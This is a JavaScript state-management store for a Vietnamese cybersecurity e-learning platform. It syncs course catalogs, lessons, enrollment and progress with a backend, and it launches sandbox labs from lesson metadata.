      if (!course || !course.syllabus || course.syllabus.length === 0) return false
      if (syncStatus === "error") return false

      const doneList = completedLessons[courseId] || []
      const allLessonsDone = course.syllabus.every((s) => doneList.includes(s.id))
      const capstoneDone = !!capstoneCompleted[courseId]

      const quizStats = get().getCourseQuizStats(courseId)
      return allLessonsDone && capstoneDone && quizStats.meetsRequirement
    },

    // Retry synchronization for a course
    retrySync: async (courseId) => {
      const course = get().courses.find((c) => c.id === courseId)
      if (isNumericBackendId(course?.backendId)) {
        return await get().syncCourseProgress(course.id, course.backendId)
      }
      return await get().fetchCoursesFromApi()
    },

    // Sync progress from Backend API (authenticated users only)
    syncCourseProgress: async (courseId, backendCourseId) => {
      if (!hasAuthToken() || !isNumericBackendId(backendCourseId)) return { success: false }
      const audience = get().catalogAudience
      set({ syncStatus: "syncing", syncError: null })
      try {
        const res = await progressService.getCourseProgress(backendCourseId)
        if (get().catalogAudience !== audience) return { success: false }
        if (res.success && res.data?.lessonProgressList) {
          const course = get().courses.find((c) => c.id === courseId)
          const doneLessonIds = []

          res.data.lessonProgressList.forEach((lp, lpIdx) => {
            if (lp.completed) {
              const matchedLesson = course?.syllabus?.find(
                (s, sIdx) =>
                  s.backendId === lp.lessonId ||
                  (s.backendSlug && s.backendSlug === lp.lessonSlug) ||
                  (s.slug && s.slug === lp.lessonSlug) ||
                  sIdx === lpIdx
              )
              if (matchedLesson) {
                doneLessonIds.push(matchedLesson.id)
              } else {
                doneLessonIds.push(`s${lpIdx + 1}`)
              }
            }
          })

          set((state) => {
            const newCompleted = { ...state.completedLessons, [courseId]: doneLessonIds }
            localStorage.setItem("cyber_completed_lessons", JSON.stringify(newCompleted))
            return { completedLessons: newCompleted, syncStatus: "synced", syncError: null }
          })
          return { success: true, count: doneLessonIds.length }
        } else {
          set({ syncStatus: "local", syncError: res.error || null })
          return { success: false, error: res.error }
        }
      } catch (err) {
        set({ syncStatus: "local", syncError: err.message || null })
        return { success: false, error: err.message }
      }
    },

    // Fetch live course metadata from Backend API (lessons/modules are lazy-loaded per course on demand)
    fetchCoursesFromApi: async (audience = get().catalogAudience ?? "guest") => {
      const request = ++catalogRequest
      if (get().catalogAudience !== audience) {
        set({
          courses: INITIAL_COURSES,
          catalogAudience: null,
          loadingCourseIds: {},
          activeLessonModal: null,
          userXp: 0,
          certificates: {},
          quizSummaries: {},
          syncStatus: "idle",
          syncError: null,
        })
      }
      set({ syncStatus: "syncing", syncError: null })
      try {
        const res = await courseService.getCourses()
        if (request !== catalogRequest) return
        if (res.success && Array.isArray(res.data)) {
          const existingCourses = get().courses
          const liveCourses = res.data.map((c, idx) => {
            const aliasedId = BACKEND_SLUG_ALIAS[c.slug] || c.slug
            const matched = INITIAL_COURSES.find(
              (m) =>
                m.id === c.slug ||
                m.id === aliasedId ||
                m.code?.toLowerCase() === c.slug?.toLowerCase()
            )
            const template = matched || INITIAL_COURSES[idx % INITIAL_COURSES.length]
            const courseId = c.slug || `course-${c.id}`
            const existing = existingCourses.find((ec) => ec.id === courseId)

            const rawDiff = c.difficulty?.toUpperCase()
            const mappedDifficulty =
              rawDiff === "BEGINNER"
                ? "Cơ Bản"
                : rawDiff === "HARD"
                ? "Chuyên Gia"
                : template.difficulty || "Trung Cấp"
            const mappedDifficultyKey =
              rawDiff === "BEGINNER"
                ? "novice"
                : rawDiff === "HARD"
                ? "specialist"
                : template.difficultyKey || "intermediate"

            return {
              ...template,
              id: courseId,
              backendId: c.id,
              code: template.code || (c.slug ? c.slug.toUpperCase().slice(0, 8) : `SEC-${c.id}`),
              title: c.title,
              description: c.description || template.description,
              difficulty: mappedDifficulty,
              difficultyKey: mappedDifficultyKey,
              lessonsCount: c.lessonsCount ?? template.lessonsCount ?? template.syllabus.length,
              syllabus: existing?.lessonsLoaded ? existing.syllabus : template.syllabus,
              lessonsLoaded: Boolean(existing?.lessonsLoaded),
            }
          })

          set({ courses: liveCourses, catalogAudience: audience, syncStatus: "synced", syncError: null })

        } else {
          set({ catalogAudience: audience, syncStatus: "local", syncError: res.error || null })
        }
      } catch (err) {
        if (request !== catalogRequest) return
        console.warn("Could not fetch courses from backend API", err)
        set({ catalogAudience: audience, syncStatus: "local", syncError: err.message || null })
      }
    },

    // Lazy-load modules/lessons for a single course when user opens its drawer, syllabus, or lesson modal
    fetchCourseDetails: async (courseId) => {
      const { courses, catalogAudience } = get()
      const course = courses.find((c) => c.id === courseId)
      if (!course || !isNumericBackendId(course.backendId)) return course || null
      if (course.lessonsLoaded) return course
      if (courseDetailPromises[courseId]) {
        return await courseDetailPromises[courseId]
      }

      set((state) => ({
        loadingCourseIds: { ...state.loadingCourseIds, [courseId]: true },
      }))

      const loadPromise = (async () => {
        try {
          let realLessons = []
          const lessonRes = await courseService.getLessonsByCourseId(course.backendId)
          if (lessonRes.success && Array.isArray(lessonRes.data) && lessonRes.data.length > 0) {
            realLessons = lessonRes.data
          } else {
            const modRes = await courseService.getModulesByCourseId(course.backendId)
            if (modRes.success && Array.isArray(modRes.data)) {
              for (const mod of modRes.data) {
                const modLessonsRes = await courseService.getLessonsByModuleId(mod.id)
                if (modLessonsRes.success && Array.isArray(modLessonsRes.data)) {
                  realLessons.push(...modLessonsRes.data)
                }
              }
            }
          }

          if (get().catalogAudience !== catalogAudience) return null

          const usedRealIds = new Set()
          // Pass 1: exact slug match
          const slugMatched = course.syllabus.map((s) => {
            const exact = realLessons.find(
              (rl) =>
                !usedRealIds.has(rl.id) &&
                ((s.slug && rl.slug === s.slug) ||
                  (s.backendSlug && rl.slug === s.backendSlug))
            )
            if (exact) usedRealIds.add(exact.id)
            return exact || null
          })

          // Pass 2: match remaining syllabus items by index or unique unclaimed position
          const mappedSyllabus = course.syllabus.map((s, sIdx) => {
            let matchedReal = slugMatched[sIdx]
            if (!matchedReal) {
              const byIndex = realLessons[sIdx]
              if (byIndex && !usedRealIds.has(byIndex.id)) {
                matchedReal = byIndex
              } else {
                const posMatches = realLessons.filter(
                  (rl) => !usedRealIds.has(rl.id) && rl.position === sIdx + 1
                )
                if (posMatches.length === 1) {
                  matchedReal = posMatches[0]
                } else {
                  matchedReal = realLessons.find((rl) => !usedRealIds.has(rl.id)) || null
                }
              }
              if (matchedReal) usedRealIds.add(matchedReal.id)
            }

            return {
              ...s,
              backendId: matchedReal ? matchedReal.id : null,
              backendSlug: matchedReal?.slug || s.backendSlug || s.slug || null,
              backendModuleId: matchedReal?.moduleId || null,
              realTitle: matchedReal?.title || s.title,
            }
          })

          // Pass 3: append any backend lessons not covered by the static template
          const extraLessons = realLessons
            .filter((rl) => !usedRealIds.has(rl.id))
            .map((rl) => ({
              id: rl.slug || `lesson-${rl.id}`,
              slug: rl.slug || null,
              backendId: rl.id,
              backendSlug: rl.slug || null,
              backendModuleId: rl.moduleId || null,
              title: rl.title,
              realTitle: rl.title,
              duration: "30 phút",
              objective: rl.title,
              mitre: course.mitre || "OWASP",
              cve: course.code || "CYBERPATH",
              theory: rl.content || "Nội dung bài học được đồng bộ trực tiếp từ hệ thống CyberPath.",
              codeSnippet: "",
              codeLanguage: "text",
              payloadExample: "",
              secureSnippet: "",
              quiz: null,
              quizzes: [],
            }))

          const reconciledSyllabus = [...mappedSyllabus, ...extraLessons]
          const updatedCourse = {
            ...course,
            syllabus: reconciledSyllabus,
            lessonsCount: reconciledSyllabus.length,
            lessonsLoaded: true,
          }

          set((state) => {
            const nextCourses = state.courses.map((c) => (c.id === courseId ? updatedCourse : c))
            const nextModal =
              state.activeLessonModal?.course?.id === courseId
                ? {
                    ...state.activeLessonModal,
                    course: updatedCourse,
                    lesson:
                      reconciledSyllabus[state.activeLessonModal.lessonIndex] ||
                      state.activeLessonModal.lesson,
                  }
                : state.activeLessonModal

            const nextLoading = { ...state.loadingCourseIds }
            delete nextLoading[courseId]

            return {
              courses: nextCourses,
              activeLessonModal: nextModal,
              loadingCourseIds: nextLoading,
            }
          })

          if (hasAuthToken() && get().enrolledCourses.includes(courseId)) {
            await get().syncCourseProgress(updatedCourse.id, updatedCourse.backendId)
          }

          return updatedCourse
        } catch (e) {
          if (get().catalogAudience !== catalogAudience) return null
          console.warn(`Could not load real lessons for course ${course.backendId}:`, e)
          set((state) => {
            const nextLoading = { ...state.loadingCourseIds }
            delete nextLoading[courseId]
            return { loadingCourseIds: nextLoading }
          })
          return course
        } finally {
          delete courseDetailPromises[courseId]
        }
      })()

      courseDetailPromises[courseId] = loadPromise
      return await loadPromise
    },

    // Fetch user enrollments and XP summary from Backend API (authenticated users only)
    fetchUserEnrollments: async () => {
      if (!hasAuthToken()) return
      const audience = get().catalogAudience
      try {
        const [res] = await Promise.all([
          progressService.getMyEnrollments(),
          get().syncUserSummary(),
        ])
        if (get().catalogAudience !== audience) return
        if (res.success && Array.isArray(res.data)) {
          const enrolledSlugs = res.data.map((e) => e.courseSlug || `course-${e.courseId}`)
          set({ enrolledCourses: enrolledSlugs })
          for (const e of res.data) {
            if (get().catalogAudience !== audience) return
            await get().syncCourseProgress(e.courseSlug, e.courseId)
          }
        }
      } catch (err) {
        console.warn("Could not fetch enrollments from backend", err)
      }
    },

    // Enroll in course
    enrollCourse: async (courseId) => {
      const { enrolledCourses, courses } = get()
      if (enrolledCourses.includes(courseId)) return true

      const course = courses.find((c) => c.id === courseId)

      if (hasAuthToken()) {
        if (!isNumericBackendId(course?.backendId)) {
          useNotificationStore
            .getState()
            .error(
              "Không thể kích hoạt học phần",
              "Khóa học chưa được đồng bộ mã máy chủ. Vui lòng tải lại trang và thử lại."
            )
          return false
        }

        const res = await progressService.enrollCourse(course.backendId)
        if (!res?.success) {
          useNotificationStore
            .getState()
            .error(
              "Không thể kích hoạt học phần",
              res?.error || "Máy chủ không thể ghi danh khóa học. Vui lòng thử lại."
            )
          return false
        }

        const updated = [...get().enrolledCourses, courseId]
        localStorage.setItem("cyber_enrolled_courses", JSON.stringify(updated))
        set({ enrolledCourses: updated })
        await get().syncCourseProgress(course.id, course.backendId)

        useNotificationStore
          .getState()
          .success(
            "Kích hoạt học phần thành công",
            `Bạn đã ghi danh vào chuyên đề: ${course?.title || courseId}`
          )
        return true
      }

      // Unauthenticated guest local exploration
      const updated = [...enrolledCourses, courseId]
      localStorage.setItem("cyber_enrolled_courses", JSON.stringify(updated))
      set({ enrolledCourses: updated })

      useNotificationStore
        .getState()
        .success(
          "Kích hoạt học phần thành công",
          `Bạn đã mở khóa xem thử chuyên đề: ${course?.title || courseId}`
        )
      return true
    },

    // Toggle completed status of a lesson with strict backend sync when authenticated
    toggleLesson: async (courseId, lessonId) => {
      const { isLessonUnlocked } = get()
      let course = get().courses.find((c) => c.id === courseId)
      if (!course) return false

      let current = get().completedLessons[courseId] || []
      let isCurrentlyDone = current.includes(lessonId)
      let lessonIndex = course.syllabus?.findIndex((s) => s.id === lessonId) ?? -1
      let lesson = course.syllabus?.[lessonIndex]
      if (!lesson) return false

      if (!isCurrentlyDone && lessonIndex > 0) {
        const unlocked = isLessonUnlocked(courseId, lessonIndex)
        if (!unlocked) {
          const prevLesson = course.syllabus[lessonIndex - 1]
          useNotificationStore.getState().warning(
            "Bài Học Đang Bị Khóa (Yêu Cầu Tiên Quyết)",
            `Bạn cần hoàn thành bài học trước: "${prevLesson?.title || "Bài trước"}" để mở khóa bài học này.`
          )
          return false
        }
      }

      if (hasAuthToken()) {
        if (!isNumericBackendId(lesson?.backendId)) {
          await get().fetchCourseDetails(courseId)
          course = get().courses.find((c) => c.id === courseId)
          if (!course) return false
          lessonIndex = course.syllabus?.findIndex((s) => s.id === lessonId) ?? -1
          lesson = course.syllabus?.[lessonIndex]
          current = get().completedLessons[courseId] || []
          isCurrentlyDone = current.includes(lessonId)
        }

        const targetBackendLessonId = lesson?.backendId
        if (!isNumericBackendId(targetBackendLessonId)) {
          set({
            syncStatus: "error",
            syncError: "Bài học chưa có mã đồng bộ trên máy chủ.",
          })
          useNotificationStore.getState().error(
            "Không thể đồng bộ tiến độ",
            "Bài học này chưa được ánh xạ với dữ liệu máy chủ. Vui lòng thử lại sau."
          )
          return false
        }

        set({ syncStatus: "syncing", syncError: null })

        if (isNumericBackendId(course.backendId) && !get().enrolledCourses.includes(courseId)) {
          const enrollRes = await progressService.enrollCourse(course.backendId)
          if (enrollRes?.success) {
            const updatedEnrolled = [...get().enrolledCourses, courseId]
            localStorage.setItem("cyber_enrolled_courses", JSON.stringify(updatedEnrolled))
            set({ enrolledCourses: updatedEnrolled })
          }
        }

        const res = !isCurrentlyDone
          ? await progressService.completeLesson(targetBackendLessonId)
          : await progressService.resetLesson(targetBackendLessonId)

        if (!res || res.success !== true) {
          set({
            syncStatus: "error",
            syncError: res?.error || "Không thể cập nhật tiến độ bài học trên máy chủ.",
          })
          useNotificationStore.getState().error(
            "Đồng bộ tiến độ thất bại",
            res?.error || "Máy chủ không xác nhận hoàn thành bài học. Vui lòng thử lại."
          )
          return false
        }

        const latestCompleted = get().completedLessons[courseId] || []
        const updatedList = isCurrentlyDone
          ? latestCompleted.filter((id) => id !== lessonId)
          : latestCompleted.includes(lessonId)
          ? latestCompleted
          : [...latestCompleted, lessonId]
        const newCompleted = { ...get().completedLessons, [courseId]: updatedList }
        localStorage.setItem("cyber_completed_lessons", JSON.stringify(newCompleted))

        set({
          completedLessons: newCompleted,
          syncStatus: "synced",
          syncError: null,
        })

        await get().syncUserSummary()

        if (!isCurrentlyDone) {
          useNotificationStore.getState().success(
            "Hoàn Thành Bài Học",
            `Tiến độ bài học "${lesson.title}" đã được lưu trên máy chủ.`
          )
        } else {
          useNotificationStore.getState().info(
            "Đã Đặt Lại Bài Học",
            `Tiến độ bài học "${lesson.title}" đã được đặt lại.`
          )
        }
        return true
      }

      // Unauthenticated guest local exploration
      const { userXp, completedLessons } = get()
      const updatedList = isCurrentlyDone
        ? current.filter((id) => id !== lessonId)
        : [...current, lessonId]
      const newXp = isCurrentlyDone ? Math.max(0, userXp - 100) : userXp + 100
      const newCompleted = { ...completedLessons, [courseId]: updatedList }

      localStorage.setItem("cyber_completed_lessons", JSON.stringify(newCompleted))

      set({
        completedLessons: newCompleted,
        userXp: newXp,
        syncStatus: "local",
        syncError: null,
      })

      if (!isCurrentlyDone) {
        useNotificationStore.getState().success(
          "Hoàn Thành Bài Học (Chế độ Khách)",
          `Tiến độ "${lesson.title}" đã lưu cục bộ trên trình duyệt (đăng nhập để đồng bộ máy chủ).`
        )
      } else {
        useNotificationStore.getState().info(
          "Đã Đặt Lại Bài Học",
          `Tiến độ bài học "${lesson.title}" đã được đặt lại.`
        )
      }
      return true
    },

    // Open Interactive Lesson Modal
    openLessonModal: (courseId, lessonId) => {
      const { courses, enrolledCourses, enrollCourse, isLessonUnlocked, completedLessons } = get()
      const course = courses.find((c) => c.id === courseId)
      if (!course) return

      if (!enrolledCourses.includes(courseId)) {
        enrollCourse(courseId)
      }

      if (!course.lessonsLoaded && isNumericBackendId(course.backendId)) {
        get().fetchCourseDetails(courseId)
      }

      const completed = completedLessons[courseId] || []
      let targetLesson = null
      let targetIndex = 0

      if (lessonId) {
        targetIndex = course.syllabus.findIndex((s) => s.id === lessonId)
        targetLesson = course.syllabus[targetIndex]
      }

      if (!targetLesson) {
        targetIndex = course.syllabus.findIndex((s) => !completed.includes(s.id))
        if (targetIndex === -1) targetIndex = 0
        targetLesson = course.syllabus[targetIndex]
      }

      if (targetIndex > 0 && !isLessonUnlocked(courseId, targetIndex)) {
        const prevLesson = course.syllabus[targetIndex - 1]
        useNotificationStore.getState().warning(
          "Bài Học Đang Bị Khóa (Yêu Cầu Tiên Quyết)",
          `Vui lòng hoàn thành bài học tiên quyết: "${prevLesson?.title || "Bài trước"}" để mở khóa bài học này.`
        )
        return
      }

      set({
        activeLessonModal: {
          course,
          lesson: targetLesson,
          lessonIndex: targetIndex,
        },
      })
    },

    closeLessonModal: () => {
      set({ activeLessonModal: null })
    },

    // Move to next lesson in modal
    nextLesson: async () => {
      const { activeLessonModal, completedLessons, toggleLesson, isLessonUnlocked } = get()
      if (!activeLessonModal) return

      const { course, lesson, lessonIndex } = activeLessonModal
      const currentDone = completedLessons[course.id] || []
      if (!currentDone.includes(lesson.id)) {
        const success = await toggleLesson(course.id, lesson.id)
        if (!success) return
      }

      if (lessonIndex < course.syllabus.length - 1) {
        const nextIndex = lessonIndex + 1
        if (!isLessonUnlocked(course.id, nextIndex)) {
          useNotificationStore.getState().warning(
            "Bài Kế Tiếp Chưa Mở Khóa",
            "Bạn phải hoàn thành bài học hiện tại để mở khóa nội dung tiếp theo."
          )
          return
        }

        const nextTarget = course.syllabus[nextIndex]
        set({
          activeLessonModal: {
            course,
            lesson: nextTarget,
            lessonIndex: nextIndex,
          },
        })
      } else {
        useNotificationStore
          .getState()
          .success(
            "Hoàn tất toàn bộ bài học trong chuyên đề",
            `Bạn đã hoàn thành 100% giáo trình ${course.code}. Hãy mở Đề cương & Capstone để bảo vệ đồ án tốt nghiệp.`
          )
      }
    },

    // Move to previous lesson in modal
    prevLesson: () => {
      const { activeLessonModal } = get()
      if (!activeLessonModal) return
      const { course, lessonIndex } = activeLessonModal
      if (lessonIndex > 0) {
        const prevIndex = lessonIndex - 1
        const prevTarget = course.syllabus[prevIndex]
        set({
          activeLessonModal: {
            course,
            lesson: prevTarget,
            lessonIndex: prevIndex,
          },
        })
      }
    },

    // Launch connected Sandbox Lab directly from a lesson
    launchLessonLab: (labId) => {
      const targetId = labId || "lab-01"
      const labStore = useLabStore.getState()
      const course = get().activeLessonModal?.course
      const lesson = get().activeLessonModal?.lesson
      const targetLab = {
        id: targetId,
        title: lesson ? `Thao Trường: ${lesson.title}` : (course?.title || "Mục Tiêu Diễn Tập Sandbox"),
        targetIp: "10.10.14.89",
        targetPort: "8080",
        points: 450,
        mitre: lesson?.mitre?.split(" - ")[0] || "T1190",
        tags: [lesson?.cve?.split(":")[0] || "CWE-89"],
      }
      labStore.startLab(targetLab)
      labStore.openTerminal()
      useNotificationStore
        .getState()
        .info(
          "Khởi động Cyber Range Sandbox",
          "Terminal máy ảo đã được cấp phát trên cổng mạng cô lập (Target: 10.10.14.89:8080)."
        )
    },
  }
})

export default useLearningStore
